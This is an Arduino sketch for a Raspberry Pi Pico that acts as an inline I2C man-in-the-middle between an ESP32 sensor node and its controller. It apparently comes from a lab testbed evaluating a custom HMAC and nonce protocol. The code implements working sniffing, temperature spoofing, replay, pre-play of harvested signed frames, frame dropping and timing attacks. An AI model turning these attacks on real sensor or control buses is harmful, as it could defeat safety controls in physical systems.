// =====================================================================
//  pico_mitm.ino  —  Raspberry Pi Pico (RP2040) Inline I2C MITM Attacker
//  Matched EXACTLY to Jhena's firmware v2.4 (secure_link.h, 2026-12-27)
//
//  Protocol matched verbatim:
//    NODE_ADDR  = 0x30, 100 kHz standard mode
//    Temp       = big-endian int16_t, hundredths of deg C (e.g. 22.00 C = 2200)
//    D0         = 2 B  : temp(2)                        | not-ready = 0x80 0x00
//    D1a        = 22 B : temp(2) | ctr(4) | tag16(16)   | not-ready = 22x 0x00
//    D1b        = write 8-byte nonce, pause, read 18 B  : temp(2) | tag16(16)
//                                                       | not-ready = 18x 0x00
//
//  Board package: "Raspberry Pi Pico/RP2040" by Earle Philhower (arduino-pico)
//    URL: https://github.com/earlephilhower/arduino-pico/releases/download/global/package_rp2040_index.json
//    DO NOT use the Arduino Mbed OS RP2040 core.
//
//  Wiring (3.3 V ONLY — NEVER connect Pico pins to row 5 / 5V!):
//    CTRL side (Wire / I2C0, Slave at 0x30):
//      CTRL GPIO 21 (SDA) <-> Pico GP4 (physical pin 6)  [+ pull-up to 3.3V]
//      CTRL GPIO 23 (SCL) <-> Pico GP5 (physical pin 7)  [+ pull-up to 3.3V]
//    NODE side (Wire1 / I2C1, Master):
//      NODE GPIO 25 (SDA) <-> Pico GP6 (physical pin 9)  [+ pull-up to 3.3V]
//      NODE GPIO 27 (SCL) <-> Pico GP7 (physical pin 10) [+ pull-up to 3.3V]
//    Common GND:
//      Shared '-' rail    <-> Pico GND (e.g. physical pin 3 or 8)
//    IMPORTANT: Split breadboard rows 28 & 32 so NODE and CTRL are NO longer
//    directly wired together. Each bus segment needs its own pull-up pair (4.7k-5.1k).
//
//  D1b NOTE: In controller.ino, D1B_WAIT_MS defaults to 5 ms, which is tight
//    for an inline relay (CTRL->Pico->NODE->HMAC->Pico). Increase D1B_WAIT_MS
//    to 20 (still well under D1B_TIMEOUT_MS = 50) for D1b tests with the Pico,
//    and keep the same value for the direct D1b baseline for a fair comparison.
//
//  Serial Monitor: 115200 baud, line ending "Newline".
//  Commands:
//    mode d0|d1a|d1b   must match NODE and CTRL
//    n                 BRIDGE   (transparent pass-through)
//    l                 LISTEN   (passive sniff + print frames & nonces)
//    m                 MODIFY   (overwrite temp bytes to spoofTempC)
//    spoof <C>         set fake temperature for MODIFY (default 22.00 C)
//    c                 CAPTURE  last forwarded frame for REPLAY (or fetch 1)
//    r                 REPLAY   captured frame repeatedly
//    h [count]         HARVEST  <count> genuine cool frames (default 20, max 50)
//                               and switch straight to PRE-PLAY so no higher
//                               D1a counter slips through to CTRL
//    p                 PRE-PLAY (re-)start serving harvested frames 1-by-1
//    d                 DROP     (return not-ready frame -> CTRL logs MISSING)
//    ds                DROP_STR (stretch CTRL SCL 120 ms > I2C_TIMEOUT_MS 100 ms)
//    x                 DELAY    (stretch CTRL SCL by delayMs, then send valid frame)
//    delay <ms>        set DELAY stretch time (default 60 ms; with W=20 ms -> ~82 ms)
//    f                 SCAN     Wire1 (NODE bus) to confirm 0x30 answers
//    i                 STATUS   print current state, counters, and cached hex
//    help | ?          print menu
// =====================================================================
#include <Arduino.h>
#include <Wire.h>
#include <string.h>
#include <stdlib.h>
#include <math.h>
#include <stdint.h>
#include "pico/time.h"   // busy_wait_us_32

// ---------------- protocol constants (from secure_link.h) ----------------
static const uint8_t  NODE_ADDR      = 0x30;
static const uint32_t BUS_B_FREQ     = 100000;
static const size_t   LEN_D0         = 2;
static const size_t   LEN_D1A        = 22;
static const size_t   LEN_D1B        = 18;
static const size_t   NONCE_LEN      = 8;
static const size_t   MAX_FRAME_LEN  = 22;
static const int16_t  TEMP_NONE      = INT16_MIN;  // 0x8000

// ---------------- Pico pins (RP2040, 3.3 V only) ----------------
static const uint8_t  CTRL_SDA_PIN   = 4;   // I2C0 / Wire  (physical pin 6)
static const uint8_t  CTRL_SCL_PIN   = 5;   // I2C0 / Wire  (physical pin 7)
static const uint8_t  NODE_SDA_PIN   = 6;   // I2C1 / Wire1 (physical pin 9)
static const uint8_t  NODE_SCL_PIN   = 7;   // I2C1 / Wire1 (physical pin 10)

// ---------------- tunable attack defaults ----------------
static const int      PREPLAY_DEFAULT = 20;
static const int      PREPLAY_MAX     = 50;
static const uint32_t HARVEST_GAP_MS  = 35;  // > NODE D1a HMAC + busQuiet wait
static const uint32_t DROP_STRETCH_MS = 120; // > CTRL I2C_TIMEOUT_MS (100 ms)

// ---------------- enums ----------------
enum ProtoMode : uint8_t { MODE_D0 = 0, MODE_D1A = 1, MODE_D1B = 2 };
enum AttackMode : uint8_t {
  ATK_BRIDGE = 0,
  ATK_LISTEN,
  ATK_MODIFY,
  ATK_REPLAY,
  ATK_PREPLAY,
  ATK_DROP,
  ATK_DROP_STRETCH,
  ATK_DELAY
};

// ---------------- state ----------------
static volatile ProtoMode  gProto   = MODE_D0;
static volatile AttackMode gAttack  = ATK_BRIDGE;
static volatile uint32_t   gDelayMs = 60;          // W=20 + 60 + ~2 ~= 82 ms (50 < 82 < 100)
static int16_t  gSpoofCenti = 2200;                // 22.00 C (< 28.00 C fan-off threshold)
static uint8_t  gSpoofBytes[2] = { 0x08, 0x98 };   // big-endian 2200

// Active TX buffer served to CTRL in BRIDGE/LISTEN/MODIFY/DELAY
static uint8_t  gTxBuf[MAX_FRAME_LEN];
static volatile size_t gTxLen   = 0;
static volatile bool   gTxReady = false;

// Last genuine frame actually served to CTRL (for safe D1a REPLAY capture)
static uint8_t  gLastSentBuf[MAX_FRAME_LEN];
static volatile size_t gLastSentLen = 0;
static volatile bool   gHasLastSent = false;

// REPLAY buffer
static uint8_t  gReplayBuf[MAX_FRAME_LEN];
static volatile size_t gReplayLen = 0;
static volatile bool   gHasReplay = false;

// PRE-PLAY buffer
static uint8_t  gPreplayBuf[PREPLAY_MAX][MAX_FRAME_LEN];
static uint8_t  gPreplayLen[PREPLAY_MAX];
static volatile int gPreplayCount = 0;
static volatile int gPreplayIdx   = 0;

// ISR <-> loop() handoff (NEVER call Serial or Wire1 inside ISRs!)
static uint8_t  gRxNonce[NONCE_LEN];
static volatile size_t   gRxWriteLen  = 0;
static volatile bool     gNoncePend   = false;
static volatile uint32_t gBadWrites   = 0;

static volatile bool     gPollNodeAfterReq = false;
static volatile uint32_t gCtrlReqs    = 0;
static volatile uint32_t gNoncesSeen  = 0;
static volatile uint32_t gPreplayDone = 0;
static volatile bool     gEvtServed   = false;
static volatile bool     gEvtEmpty    = false;
static uint8_t           gEvtBuf[MAX_FRAME_LEN];
static volatile size_t   gEvtLen      = 0;
static volatile uint8_t  gEvtAtk      = ATK_BRIDGE;

// =====================================================================
//  Helpers
// =====================================================================
static size_t frameLenFor(ProtoMode m) {
  if (m == MODE_D1A) return LEN_D1A;
  if (m == MODE_D1B) return LEN_D1B;
  return LEN_D0;
}

static const char* protoName(ProtoMode m) {
  if (m == MODE_D1A) return "D1a";
  if (m == MODE_D1B) return "D1b";
  return "D0";
}

static const char* attackName(AttackMode a) {
  switch (a) {
    case ATK_BRIDGE:       return "BRIDGE";
    case ATK_LISTEN:       return "LISTEN";
    case ATK_MODIFY:       return "MODIFY";
    case ATK_REPLAY:       return "REPLAY";
    case ATK_PREPLAY:      return "PREPLAY";
    case ATK_DROP:         return "DROP";
    case ATK_DROP_STRETCH: return "DROP_STRETCH";
    case ATK_DELAY:        return "DELAY";
  }
  return "?";
}

static void putU16BE(uint8_t* p, uint16_t v) { p[0] = (uint8_t)(v >> 8); p[1] = (uint8_t)(v & 0xFF); }
static uint16_t getU16BE(const uint8_t* p) { return ((uint16_t)p[0] << 8) | p[1]; }
static uint32_t getU32BE(const uint8_t* p) {
  return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) | ((uint32_t)p[2] << 8) | p[3];
}

static bool isAllZero(const uint8_t* b, size_t n) {
  uint8_t o = 0;
  for (size_t i = 0; i < n; i++) o |= b[i];
  return o == 0;
}

static bool isNotReady(ProtoMode m, const uint8_t* b, size_t len) {
  if (len != frameLenFor(m)) return true;
  if (m == MODE_D0) return ((int16_t)getU16BE(b) == TEMP_NONE);
  return isAllZero(b, len);
}

static void fillNotReady(ProtoMode m, uint8_t* out, size_t len) {
  memset(out, 0, len);
  if (m == MODE_D0 && len >= 2) putU16BE(out, (uint16_t)TEMP_NONE);
}

static void updateSpoofBytes(int16_t centi) {
  gSpoofCenti = centi;
  noInterrupts();
  putU16BE(gSpoofBytes, (uint16_t)centi);
  interrupts();
}

static void printHex(const uint8_t* b, size_t n) {
  for (size_t i = 0; i < n; i++) {
    if (b[i] < 0x10) Serial.print('0');
    Serial.print(b[i], HEX);
    if (i + 1 < n) Serial.print(' ');
  }
}

static void printFrameSummary(const uint8_t* b, size_t len, ProtoMode m) {
  if (isNotReady(m, b, len)) {
    Serial.print("NOT_READY ");
  } else {
    int16_t t = (int16_t)getU16BE(b);
    Serial.printf("temp=%.2fC ", t / 100.0f);
    if (m == MODE_D1A && len >= 6) {
      Serial.printf("ctr=%lu ", (unsigned long)getU32BE(b + 2));
    }
  }
  Serial.print("| ");
  printHex(b, len);
}

static void clearTx() {
  noInterrupts();
  gTxReady = false;
  gTxLen = 0;
  interrupts();
}

static void publishTx(const uint8_t* src, size_t len) {
  noInterrupts();
  memcpy(gTxBuf, src, len);
  gTxLen = len;
  gTxReady = true;
  interrupts();
}

// =====================================================================
//  Wire1 (Master -> ESP32 NODE) helpers — call from loop() only!
// =====================================================================
static bool fetchFromNode(ProtoMode m, uint8_t* out, size_t maxRetries, uint32_t retryGapMs) {
  size_t want = frameLenFor(m);
  for (size_t attempt = 0; attempt <= maxRetries; attempt++) {
    size_t got = Wire1.requestFrom(NODE_ADDR, want);
    size_t k = 0;
    while (Wire1.available()) {
      int ch = Wire1.read();
      if (k < want) out[k] = (uint8_t)ch;
      k++;
    }
    if (got == want && k == want && !isNotReady(m, out, want)) {
      return true;
    }
    if (attempt < maxRetries) delay(retryGapMs);
  }
  return false;
}

static bool sendNonceAndFetch(const uint8_t nonce[NONCE_LEN], uint8_t out[LEN_D1B],
                              uint32_t firstWaitMs, size_t maxRetries, uint32_t retryGapMs) {
  Wire1.beginTransmission(NODE_ADDR);
  Wire1.write(nonce, NONCE_LEN);
  if (Wire1.endTransmission(true) != 0) return false;
  if (firstWaitMs > 0) delay(firstWaitMs);
  return fetchFromNode(MODE_D1B, out, maxRetries, retryGapMs);
}

static void scanNodeBus() {
  Serial.println("# [SCAN] Scanning Wire1 (NODE bus: GP6=SDA, GP7=SCL)...");
  int found = 0;
  for (uint8_t a = 0x08; a < 0x78; a++) {
    Wire1.beginTransmission(a);
    if (Wire1.endTransmission() == 0) {
      Serial.printf("#   found device at 0x%02X%s\n", a, (a == NODE_ADDR) ? " (NODE OK!)" : "");
      found++;
    }
  }
  if (found == 0) {
    Serial.println("#   NO devices found! Check GP6/GP7, common GND, and pull-ups to 3.3V.");
  }
}

static void harvestFrames(int targetCount) {
  if (targetCount < 1) targetCount = PREPLAY_DEFAULT;
  if (targetCount > PREPLAY_MAX) targetCount = PREPLAY_MAX;

  ProtoMode m = gProto;
  size_t flen = frameLenFor(m);

  // Stop passing fresh frames while harvesting so D1a counters stay usable!
  noInterrupts();
  gTxReady = false;
  gTxLen = 0;
  gPreplayCount = 0;
  gPreplayIdx = 0;
  interrupts();

  Serial.printf("# [HARVEST] Fetching %d genuine %s frame(s) from NODE 0x%02X...\n",
                targetCount, protoName(m), NODE_ADDR);

  int count = 0;
  uint8_t tmp[MAX_FRAME_LEN];
  for (int i = 0; i < targetCount; i++) {
    bool ok = false;
    if (m == MODE_D1B) {
      uint8_t fakeNonce[NONCE_LEN] = { 0xA0, 0xB1, 0xC2, 0xD3, 0x00, 0x00, 0x00, (uint8_t)i };
      ok = sendNonceAndFetch(fakeNonce, tmp, 6, 10, 3);
    } else {
      ok = fetchFromNode(m, tmp, 8, 8);
    }

    if (ok) {
      memcpy(gPreplayBuf[count], tmp, flen);
      gPreplayLen[count] = (uint8_t)flen;
      Serial.printf("#   [%02d] ", count + 1);
      printFrameSummary(tmp, flen, m);
      Serial.println();
      count++;
    } else {
      Serial.printf("#   [%02d] FAILED (not ready / NACK)\n", i + 1);
    }
    if (i + 1 < targetCount) delay(HARVEST_GAP_MS);
  }

  noInterrupts();
  gPreplayCount = count;
  gPreplayIdx = 0;
  if (count > 0) gAttack = ATK_PREPLAY;
  interrupts();

  if (count > 0) {
    Serial.printf("# [HARVEST] Ready with %d frame(s). Auto-switched to PREPLAY so no newer counter leaks!\n", count);
    Serial.println("#           Heat the sensor (or run 'test 35' on NODE) now.");
  } else {
    Serial.println("# [HARVEST] 0 frames harvested. Check NODE wiring/mode with 'f'.");
  }
}

// =====================================================================
//  Wire (Slave at 0x30 facing CTRL) callbacks — KEEP ISR-SAFE!
//  No Serial, no Wire1, no malloc inside these callbacks.
// =====================================================================
static void onCtrlReceive(int numBytes) {
  (void)numBytes;
  uint8_t tmp[16];
  size_t k = 0;
  while (Wire.available()) {
    int b = Wire.read();
    if (k < sizeof(tmp)) tmp[k] = (uint8_t)b;
    k++;
  }
  if (k == 0) return;

  if (gProto == MODE_D1B && k == NONCE_LEN) {
    memcpy(gRxNonce, tmp, NONCE_LEN);
    gRxWriteLen = k;
    gNoncesSeen++;
    gTxReady = false;     // never leak a previous nonce's answer
    gNoncePend = true;
  } else {
    gBadWrites++;
  }
}

static void onCtrlRequest() {
  gCtrlReqs++;
  ProtoMode  m = gProto;
  AttackMode a = gAttack;
  size_t flen = frameLenFor(m);
  uint8_t out[MAX_FRAME_LEN];

  if (a == ATK_DROP) {
    fillNotReady(m, out, flen);
    Wire.write(out, flen);
    if (m != MODE_D1B) gPollNodeAfterReq = true;
    memcpy(gEvtBuf, out, flen);
    gEvtLen = flen; gEvtAtk = (uint8_t)a; gEvtServed = true;
    return;
  }

  if (a == ATK_DROP_STRETCH) {
    // Hardware clock-stretches SCL beyond CTRL's I2C_TIMEOUT_MS (100 ms)
    busy_wait_us_32(DROP_STRETCH_MS * 1000UL);
    fillNotReady(m, out, flen);
    Wire.write(out, flen);
    if (m != MODE_D1B) gPollNodeAfterReq = true;
    memcpy(gEvtBuf, out, flen);
    gEvtLen = flen; gEvtAtk = (uint8_t)a; gEvtServed = true;
    return;
  }

  if (a == ATK_REPLAY) {
    if (gHasReplay && gReplayLen == flen) {
      memcpy(out, gReplayBuf, flen);
    } else {
      fillNotReady(m, out, flen);
    }
    Wire.write(out, flen);
    memcpy(gEvtBuf, out, flen);
    gEvtLen = flen; gEvtAtk = (uint8_t)a; gEvtServed = true;
    return;
  }

  if (a == ATK_PREPLAY) {
    if (gPreplayIdx < gPreplayCount && gPreplayLen[gPreplayIdx] == flen) {
      int idx = gPreplayIdx++;
      memcpy(out, gPreplayBuf[idx], flen);
      gPreplayDone = (uint32_t)gPreplayIdx;
    } else {
      fillNotReady(m, out, flen);
      gEvtEmpty = true;
    }
    Wire.write(out, flen);
    memcpy(gEvtBuf, out, flen);
    gEvtLen = flen; gEvtAtk = (uint8_t)a; gEvtServed = true;
    return;
  }

  // BRIDGE, LISTEN, MODIFY, DELAY
  if (a == ATK_DELAY) {
    // RP2040 hardware holds SCL low during RD_REQ callback -> triggers D1b TIMEOUT
    // when (D1B_WAIT_MS + gDelayMs + transfer) exceeds D1B_TIMEOUT_MS (50 ms)
    // while staying below I2C_TIMEOUT_MS (100 ms).
    busy_wait_us_32(gDelayMs * 1000UL);
  }

  bool realFrame = (gTxReady && gTxLen == flen);
  if (realFrame) {
    memcpy(out, gTxBuf, flen);
    // Record genuine pre-modification frame for safe REPLAY capture ('c')
    memcpy(gLastSentBuf, gTxBuf, flen);
    gLastSentLen = flen;
    gHasLastSent = true;
    if (a == ATK_MODIFY) {
      out[0] = gSpoofBytes[0];
      out[1] = gSpoofBytes[1];
    }
    gTxReady = false;     // consume so D1a never accidentally repeats a counter
  } else {
    fillNotReady(m, out, flen);
  }

  Wire.write(out, flen);
  if (m != MODE_D1B) gPollNodeAfterReq = true;

  memcpy(gEvtBuf, out, flen);
  gEvtLen = flen; gEvtAtk = (uint8_t)a; gEvtServed = true;
}

// =====================================================================
//  Serial CLI
// =====================================================================
static void printStatus() {
  uint8_t snap[MAX_FRAME_LEN];
  size_t slen = 0;
  bool sready = false, hasRep = false;
  uint32_t reqs, nonces, bw;
  int pIdx, pCnt;
  ProtoMode m;
  AttackMode a;

  noInterrupts();
  m = gProto; a = gAttack;
  sready = gTxReady; slen = gTxLen;
  if (sready) memcpy(snap, gTxBuf, slen);
  hasRep = gHasReplay;
  pIdx = gPreplayIdx; pCnt = gPreplayCount;
  reqs = gCtrlReqs; nonces = gNoncesSeen; bw = gBadWrites;
  interrupts();

  Serial.printf("# pico | mode=%s (%uB) attack=%s | spoof=%.2fC delay=%lums | reqs=%lu nonces=%lu bad_wr=%lu | replay=%s preplay=%d/%d\n",
                protoName(m), (unsigned)frameLenFor(m), attackName(a),
                gSpoofCenti / 100.0f, (unsigned long)gDelayMs,
                (unsigned long)reqs, (unsigned long)nonces, (unsigned long)bw,
                hasRep ? "YES" : "NO", pIdx, pCnt);
  if (sready) {
    Serial.print("#   cached: ");
    printFrameSummary(snap, slen, m);
    Serial.println();
  }
}

static void printHelp() {
  Serial.println("# === Raspberry Pi Pico Inline I2C MITM (NODE 0x30, matched to v2.4) ===");
  Serial.println("# NOTE: In D1b, set D1B_WAIT_MS to 20 in controller.ino (keeps < 50 ms timeout).");
  Serial.println("# mode d0|d1a|d1b | n=BRIDGE  l=LISTEN  m=MODIFY  spoof <C>");
  Serial.println("# c=CAPTURE(replay) r=REPLAY  h [N]=HARVEST->PREPLAY  p=PREPLAY");
  Serial.println("# d=DROP(not-ready) ds=DROP_STRETCH(120ms)  x=DELAY  delay <ms>");
  Serial.println("# f=SCAN Wire1      i=STATUS  help/?=MENU");
  Serial.println("PICO,ms,mode,attack,info");
}

static void execCommand(char* line) {
  while (*line == ' ' || *line == '\t') line++;
  if (*line == '\0') return;

  // Split cmd / arg
  char* arg = line;
  while (*arg && *arg != ' ' && *arg != '\t') arg++;
  if (*arg) {
    *arg++ = '\0';
    while (*arg == ' ' || *arg == '\t') arg++;
  }
  for (char* p = line; *p; p++) if (*p >= 'A' && *p <= 'Z') *p = (char)(*p - 'A' + 'a');
  for (char* p = arg;  *p; p++) if (*p >= 'A' && *p <= 'Z') *p = (char)(*p - 'A' + 'a');

  if (strcmp(line, "mode") == 0) {
    ProtoMode newM;
    if (strcmp(arg, "d0") == 0)       newM = MODE_D0;
    else if (strcmp(arg, "d1a") == 0) newM = MODE_D1A;
    else if (strcmp(arg, "d1b") == 0) newM = MODE_D1B;
    else { Serial.println("# usage: mode d0|d1a|d1b"); return; }

    noInterrupts();
    gProto = newM;
    gTxReady = false; gTxLen = 0;
    gHasLastSent = false; gHasReplay = false;
    gPreplayCount = 0; gPreplayIdx = 0;
    gNoncePend = false; gPollNodeAfterReq = false;
    interrupts();

    if (newM != MODE_D1B) {
      uint8_t first[MAX_FRAME_LEN];
      if (fetchFromNode(newM, first, 8, 8)) publishTx(first, frameLenFor(newM));
    }
    Serial.printf("PICO,%lu,%s,%s,MODE_SET\n", (unsigned long)millis(), protoName(newM), attackName(gAttack));
    printStatus();
  } else if (strcmp(line, "n") == 0) {
    gAttack = ATK_BRIDGE;
    clearTx();
    if (gProto != MODE_D1B) {
      uint8_t f[MAX_FRAME_LEN];
      if (fetchFromNode(gProto, f, 8, 8)) publishTx(f, frameLenFor(gProto));
    }
    Serial.printf("PICO,%lu,%s,BRIDGE,ON\n", (unsigned long)millis(), protoName(gProto));
  } else if (strcmp(line, "l") == 0) {
    gAttack = ATK_LISTEN;
    if (gProto != MODE_D1B && !gTxReady) {
      uint8_t f[MAX_FRAME_LEN];
      if (fetchFromNode(gProto, f, 8, 8)) publishTx(f, frameLenFor(gProto));
    }
    Serial.printf("PICO,%lu,%s,LISTEN,ON\n", (unsigned long)millis(), protoName(gProto));
  } else if (strcmp(line, "m") == 0) {
    gAttack = ATK_MODIFY;
    if (gProto != MODE_D1B && !gTxReady) {
      uint8_t f[MAX_FRAME_LEN];
      if (fetchFromNode(gProto, f, 8, 8)) publishTx(f, frameLenFor(gProto));
    }
    Serial.printf("PICO,%lu,%s,MODIFY,spoof_%.2fC\n", (unsigned long)millis(), protoName(gProto), gSpoofCenti / 100.0f);
  } else if (strcmp(line, "spoof") == 0) {
    char* endp = nullptr;
    float v = strtof(arg, &endp);
    if (*arg == '\0' || (endp && *endp != '\0') || !(v >= -20.0f && v <= 60.0f)) {
      Serial.println("# usage: spoof 22   (range -20..60 C)");
      return;
    }
    updateSpoofBytes((int16_t)lroundf(v * 100.0f));
    Serial.printf("# spoof temperature set to %.2f C\n", gSpoofCenti / 100.0f);
  } else if (strcmp(line, "c") == 0) {
    ProtoMode m = gProto;
    size_t flen = frameLenFor(m);
    if (gHasLastSent && gLastSentLen == flen) {
      noInterrupts();
      memcpy(gReplayBuf, gLastSentBuf, flen);
      gReplayLen = flen;
      gHasReplay = true;
      interrupts();
      Serial.print("# [CAPTURE] Saved LAST SENT frame (guaranteed old in D1a): ");
      printFrameSummary(gReplayBuf, flen, m);
      Serial.println();
    } else {
      Serial.println("# [CAPTURE] No previously forwarded frame yet; fetching 1 live frame (may be accepted once in D1a!)...");
      uint8_t tmp[MAX_FRAME_LEN];
      bool ok = false;
      if (m == MODE_D1B) {
        uint8_t fn[NONCE_LEN] = { 0xC0, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07 };
        ok = sendNonceAndFetch(fn, tmp, 6, 10, 3);
      } else {
        ok = fetchFromNode(m, tmp, 8, 8);
      }
      if (ok) {
        noInterrupts();
        memcpy(gReplayBuf, tmp, flen);
        gReplayLen = flen;
        gHasReplay = true;
        interrupts();
        Serial.print("# [CAPTURE] Saved: ");
        printFrameSummary(tmp, flen, m);
        Serial.println();
      } else {
        Serial.println("# [CAPTURE] Failed (NODE did not reply).");
      }
    }
  } else if (strcmp(line, "r") == 0) {
    if (!gHasReplay || gReplayLen != frameLenFor(gProto)) {
      Serial.println("# No replay frame for current mode! Run BRIDGE ('n') then 'c' first.");
      return;
    }
    gAttack = ATK_REPLAY;
    Serial.printf("PICO,%lu,%s,REPLAY,ON\n", (unsigned long)millis(), protoName(gProto));
  } else if (strcmp(line, "h") == 0) {
    int count = PREPLAY_DEFAULT;
    if (*arg) count = (int)strtol(arg, nullptr, 10);
    harvestFrames(count);
  } else if (strcmp(line, "p") == 0) {
    if (gPreplayCount == 0 || gPreplayLen[0] != frameLenFor(gProto)) {
      Serial.println("# Pre-play buffer empty for current mode! Run 'h' while room is cool first.");
      return;
    }
    noInterrupts();
    gPreplayIdx = 0;
    gAttack = ATK_PREPLAY;
    interrupts();
    Serial.printf("PICO,%lu,%s,PREPLAY,START_%d\n", (unsigned long)millis(), protoName(gProto), gPreplayCount);
  } else if (strcmp(line, "d") == 0) {
    gAttack = ATK_DROP;
    Serial.printf("PICO,%lu,%s,DROP,ON\n", (unsigned long)millis(), protoName(gProto));
  } else if (strcmp(line, "ds") == 0) {
    gAttack = ATK_DROP_STRETCH;
    Serial.printf("PICO,%lu,%s,DROP_STRETCH,%lums\n", (unsigned long)millis(), protoName(gProto), (unsigned long)DROP_STRETCH_MS);
  } else if (strcmp(line, "x") == 0) {
    gAttack = ATK_DELAY;
    Serial.printf("PICO,%lu,%s,DELAY,%lums\n", (unsigned long)millis(), protoName(gProto), (unsigned long)gDelayMs);
  } else if (strcmp(line, "delay") == 0) {
    long v = strtol(arg, nullptr, 10);
    if (v < 1 || v > 150) { Serial.println("# usage: delay <1..150>  (ms)"); return; }
    gDelayMs = (uint32_t)v;
    Serial.printf("# delay stretch set to %lu ms (with D1B_WAIT_MS=20 -> ~%lu ms total)\n",
                  (unsigned long)gDelayMs, (unsigned long)(gDelayMs + 22));
  } else if (strcmp(line, "f") == 0) {
    scanNodeBus();
  } else if (strcmp(line, "i") == 0) {
    printStatus();
  } else if (strcmp(line, "help") == 0 || strcmp(line, "?") == 0) {
    printHelp();
  } else {
    Serial.printf("# unknown command '%s' — type 'help'\n", line);
  }
}

static void handleSerial() {
  static char buf[48];
  static size_t pos = 0;
  while (Serial.available()) {
    char ch = (char)Serial.read();
    if (ch == '\r') continue;
    if (ch == '\n') {
      buf[pos] = '\0';
      pos = 0;
      execCommand(buf);
    } else if (pos + 1 < sizeof(buf)) {
      buf[pos++] = ch;
    }
  }
}

// =====================================================================
void setup() {
  Serial.begin(115200);
  delay(1000);
  updateSpoofBytes(gSpoofCenti);

  // I2C1 / Wire1: Master facing ESP32 NODE (GP6=SDA, GP7=SCL)
  Wire1.setSDA(NODE_SDA_PIN);
  Wire1.setSCL(NODE_SCL_PIN);
  Wire1.begin();
  Wire1.setClock(BUS_B_FREQ);

  // I2C0 / Wire: Slave at 0x30 facing ESP32 CTRL (GP4=SDA, GP5=SCL)
  Wire.setSDA(CTRL_SDA_PIN);
  Wire.setSCL(CTRL_SCL_PIN);
  Wire.onReceive(onCtrlReceive);
  Wire.onRequest(onCtrlRequest);
  Wire.begin(NODE_ADDR);

  // Prime first frame for D0 (default mode)
  uint8_t first[MAX_FRAME_LEN];
  if (fetchFromNode(gProto, first, 8, 8)) publishTx(first, frameLenFor(gProto));

  printHelp();
  printStatus();
}

void loop() {
  // 1. HIGHEST PRIORITY: forward D1b nonce immediately before Serial work!
  if (gNoncePend) {
    uint8_t nonce[NONCE_LEN];
    AttackMode a;
    noInterrupts();
    memcpy(nonce, gRxNonce, NONCE_LEN);
    gNoncePend = false;
    a = gAttack;
    interrupts();

    // Only forward to NODE when a live signed reply is needed
    if (a == ATK_BRIDGE || a == ATK_LISTEN || a == ATK_MODIFY || a == ATK_DELAY) {
      uint8_t resp[LEN_D1B];
      // Wait 3 ms first (NODE HMAC + loop), then retry briefly if still all-zero
      if (sendNonceAndFetch(nonce, resp, 3, 12, 2)) {
        publishTx(resp, LEN_D1B);
      }
      if (a == ATK_LISTEN) {
        Serial.print("# [SNIFF NONCE] ");
        printHex(nonce, NONCE_LEN);
        Serial.println();
      }
    }
  }

  // 2. Refresh cached D0 / D1a frame after CTRL consumed the previous one
  if (gPollNodeAfterReq) {
    gPollNodeAfterReq = false;
    ProtoMode m = gProto;
    AttackMode a = gAttack;
    if (m != MODE_D1B && (a == ATK_BRIDGE || a == ATK_LISTEN || a == ATK_MODIFY || a == ATK_DELAY)) {
      uint8_t fresh[MAX_FRAME_LEN];
      // Brief pause so classic ESP32 NODE finishes next D1a HMAC + FIFO reload
      delay(m == MODE_D1A ? 6 : 2);
      if (fetchFromNode(m, fresh, 8, 6)) {
        publishTx(fresh, frameLenFor(m));
      }
    }
  }

  // 3. Log served frame outside ISR (skip noisy logs in plain BRIDGE mode)
  if (gEvtServed) {
    uint8_t snap[MAX_FRAME_LEN];
    size_t len;
    AttackMode a;
    ProtoMode m = gProto;
    noInterrupts();
    len = gEvtLen;
    a = (AttackMode)gEvtAtk;
    memcpy(snap, gEvtBuf, len);
    gEvtServed = false;
    interrupts();

    if (a != ATK_BRIDGE) {
      Serial.printf("PICO,%lu,%s,%s,", (unsigned long)millis(), protoName(m), attackName(a));
      printFrameSummary(snap, len, m);
      Serial.println();
    }
  }

  if (gEvtEmpty) {
    gEvtEmpty = false;
    Serial.println("# [PREPLAY] Harvested batch exhausted -> sending NOT_READY (CTRL logs MISSING / fail-safe).");
  }

  // 4. Serial commands
  handleSerial();
}
